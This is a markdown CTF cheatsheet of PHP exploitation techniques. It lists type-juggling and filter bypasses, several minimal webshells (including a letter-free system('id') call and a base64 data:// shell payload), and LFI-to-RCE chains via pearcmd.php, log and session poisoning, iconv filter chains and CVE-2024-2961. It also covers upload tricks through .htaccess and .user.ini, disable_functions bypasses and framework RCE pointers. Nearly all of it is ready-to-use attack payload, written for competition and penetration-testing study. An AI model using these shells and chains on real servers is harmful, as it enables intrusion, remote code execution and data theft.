# PHP tricks — CTF cheatsheet

Related: [file-upload.md](file-upload.md) · [deserialization.md](deserialization.md) ·
[LFI sheet](../../webctf/lfi_rfi_path_traversal_cheatsheet.md) ·
[PATT Type Juggling](../../../05-PayloadsAllTheThings/Type%20Juggling/) ·
[PATT File Inclusion](../../../05-PayloadsAllTheThings/File%20Inclusion/).

**Check the PHP version first** (`X-Powered-By`, Dockerfile `php:7.4-apache`). PHP 8 killed many juggling tricks.

## 1. Loose comparison `==`

| Expression | PHP < 8 | PHP ≥ 8 |
|---|---|---|
| `0 == "abc"` | true | **false** |
| `"1" == "01"`, `"10" == "1e1"`, `100 == "1e2"` | true | true |
| `"0e123" == "0e999"` (both numeric strings) | true | true |
| `"abc" == 0` | true | **false** |
| `null == false == 0 == "" == "0"`-style falsy mixes | true | mostly true (`"" == 0` is false in 8) |
| `"1abc" == 1` | true | **false** |
| `true == "anything-non-empty"` | true | true |
| `[] == false`, `null == []` | true | true |

- **JSON / array input beats string checks**: `{"password": true}` → `"secret" == true`. `{"code": 0}` → `"abc" == 0` (PHP < 8).
- **Magic hashes**: `md5("240610708")`, `md5("QNKCDZO")`, `sha1("aaroZmOk")`, `sha1("10932435112")` all look like `0e<digits>` → equal under `==`.
- `in_array("abc", [0])` → true in PHP < 8 (loose). `array_search`, `switch` are loose too.
- `strcmp($_GET['p'], $secret) == 0` with `p[]=x` → `strcmp` returns `NULL` (PHP < 8; TypeError in 8) → `NULL == 0`.
- `md5($_GET['a']) === md5($_GET['b'])` with `a[]=1&b[]=2` → both `NULL` (PHP < 8).
- `intval("1e3")` is `1000` since 7.1 (was `1`); `intval("0x1A", 16)`, `intval("012", 0)` = 10 (octal).
- `is_numeric(" 1")`, `is_numeric("1e3")` true; trailing whitespace accepted since PHP 8; `"0x1A"` not numeric since 7.
- Float precision: `0.1 + 0.2 == 0.3` false; `9999999999999999 == 10000000000000000` true; `"1e1000" == "1e1001"` (both INF) true.

## 2. Function quirks that bypass filters

| Check | Bypass |
|---|---|
| `preg_match('/^[a-z]+$/', $x)` | `$` matches before a final `\n` → `abc%0a`. Fix needs `\z` or the `D` flag |
| `preg_match('/^.*bad/', $x)` (no `s` flag) | `.` stops at newline → put `%0a` before the payload |
| any `preg_match` blocklist | array input → returns `false`; or exceed `pcre.backtrack_limit` (1,000,000) with a huge input → `false` |
| `preg_replace('/bad/', '', $x)` once | nested: `babadd` → `bad` |
| `preg_replace` with `/e` (PHP < 7) | replacement is eval'd |
| `str_replace('../', '', $x)` | `....//` · `..././` |
| `strpos($x, 'http') === 0` URL allow-lists | `http://allowed@evil`, `http://evil#allowed`, `parse_url` vs curl differences |
| `file_exists` / `is_file` then `include` | `php://filter/…/resource=x` is not a "file" for `is_file`, but `include` takes it |
| `escapeshellcmd` | argument injection still possible (`-o`, `--output`); only `escapeshellarg` quotes |
| `addslashes` + GBK/Big5 charset | `%bf%27` eats the backslash |
| `extract($_GET)`, `parse_str($q)`, `$$k = $v` | overwrite any variable (`_SESSION[admin]=1`) |
| `$_REQUEST` | cookie can override GET/POST depending on `request_order` |
| `assert($str)` (PHP < 8) | string is eval'd |
| `unserialize($x)` | POP chain → [deserialization.md](deserialization.md), `phpggc` |
| `==` on `hash_hmac('sha256', $arr, $k)` | array data → `NULL` (PHP < 8) |

**Parameter name mangling:** in `$_GET`/`$_POST`/`$_COOKIE` names, space, `.` and `[` become `_`.
`?user.name=x` and `?user name=x` and `?user[name=x` all arrive as `user_name` → slip past a WAF that looks for `user_name`.

**Disallowed-characters shells** (no letters / no quotes):

```php
<?=`$_GET[0]`?>                         // shortest shell: ?0=id
<?=$_GET[0]($_GET[1])?>                 // ?0=system&1=id
${_GET}[0](${_GET}[1]);                 // no quotes
(~%8C%86%8C%8B%9A%92)(~%96%9B);         // system('id') with bitwise NOT, no letters (URL-encode the bytes)
$_=[];$_=@"$_";$_=$_['!'=='@'];…        // letter-free via increment ("Array"[0] = 'A', then ++)
```

## 3. Wrappers and LFI → RCE

```
php://filter/convert.base64-encode/resource=index.php          read source
php://filter/read=string.rot13/resource=index.php              when "base64" is filtered
php://filter/convert.iconv.utf-8.utf-16/resource=index.php
php://input                     POST body is the file (needs allow_url_include for include)
data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWzBdKTs/Pg==   (needs allow_url_include)
expect://id                     (expect extension)
zip://uploads/a.zip%23shell.php       phar://uploads/a.jpg/shell.php
```

Ladder when `include($_GET['page'])` and you cannot upload:

1. **Filter chain RCE** — builds arbitrary PHP from iconv filters, no upload, no `allow_url_include`.
   Tool: `php_filter_chain_generator.py --chain '<?=`$_GET[0]`?>'` (synacktiv). Works on any `include`/`require`.
2. **pearcmd.php** (official Docker images: `register_argc_argv=On`, PEAR installed):
   `?+config-create+/&page=/usr/local/lib/php/pearcmd.php&/<?=system($_GET[0])?>+/tmp/x.php` then include `/tmp/x.php`.
3. **Session file**: put PHP in a session value → include `/var/lib/php/sessions/sess_<PHPSESSID>` (or `/tmp/sess_…`).
   No session write? `PHP_SESSION_UPLOAD_PROGRESS` in a multipart POST creates one (race it).
4. **Log poisoning**: PHP in `User-Agent` → include `/var/log/apache2/access.log`, `/var/log/nginx/access.log`, `/proc/self/fd/N`.
5. **`/proc/self/environ`** (CGI), **temp upload** `/tmp/phpXXXXXX` (race, or leak the name via `phpinfo()`).
6. **Blind file read** with only `file_get_contents`/`file()` and no output → error-based filter-chain oracle
   (search `php_filter_chains_oracle_exploit`).
7. File read on glibc < 2.39 → RCE via iconv overflow (CVE-2024-2961, search `cnext exploit`).

`phar://` + any file function (`file_exists`, `getimagesize`, `md5_file`…) unserializes phar metadata on **PHP < 8.0** → POP chain without `unserialize()`. Disguise the phar as a JPEG (polyglot).

## 4. Upload shortcuts (detail in [file-upload.md](file-upload.md))

- Extensions: `.phtml .php3 .php4 .php5 .php7 .pht .phps .phar .inc`, `shell.php.jpg` (bad `AddHandler`), `shell.php%00.jpg` (old), `shell.pHp`.
- `.htaccess`: `AddType application/x-httpd-php .jpg` · `.user.ini`: `auto_prepend_file=shell.jpg` (CGI/FPM, wait up to `user_ini.cache_ttl` = 300 s).
- `getimagesize` check → prepend `GIF89a;` or embed PHP in EXIF; image re-encoding (GD) → payload in IDAT/PLTE chunks (search `php gd bypass idat`).

## 5. After code execution is "disabled"

`disable_functions` set → try in order: `proc_open`, `popen`, `pcntl_exec`, `mail()` + `putenv("LD_PRELOAD=…")`, `FFI::cdef`, `imap_open`, `error_log` type 1, PHP-FPM socket (search `Chankro`, `disable_functions bypass <php version>`).
`open_basedir` → `glob://` listing, `chdir('sub');ini_set('open_basedir','..');chdir('..')…` trick.
Flag needs `/readflag`? You need a shell or `proc_open` — a file read is not enough.

## 6. Randomness and sessions

- `mt_rand()` / `rand()` → `php_mt_seed <outputs>`; `uniqid()` = hex microtime; `lcg_value()` weak.
- Session: `session.upload_progress`, `session.serialize_handler` mismatch (`php` vs `php_serialize`) → inject `|O:…` object.
- `$_SERVER['PHP_SELF']`, `HTTP_HOST`, `REQUEST_URI` are attacker-controlled. `$_SERVER['REMOTE_ADDR']` is not, but `X-Forwarded-For`-based "IP" checks are.

## 7. Frameworks

| Stack | Look for |
|---|---|
| Laravel | `APP_KEY` leak (`.env`, debug page) → forge encrypted cookies / unserialize gadget; debug mode + Ignition ≤ 2.5.1 (CVE-2021-3129); `/storage/logs/laravel.log`; mass assignment (`$guarded = []`) |
| Symfony | `/_profiler`, `/_fragment` + `APP_SECRET` → RCE; `app_dev.php` |
| WordPress | `wp-json/wp/v2/users`, `xmlrpc.php`, plugin version → CVE search, `wp-config.php.bak` |
| CodeIgniter / Yii / Cake | cookie/session deserialization with a leaked key, debug toolbars |
| Twig / Smarty / Blade | SSTI → [ssti.md](ssti.md) |
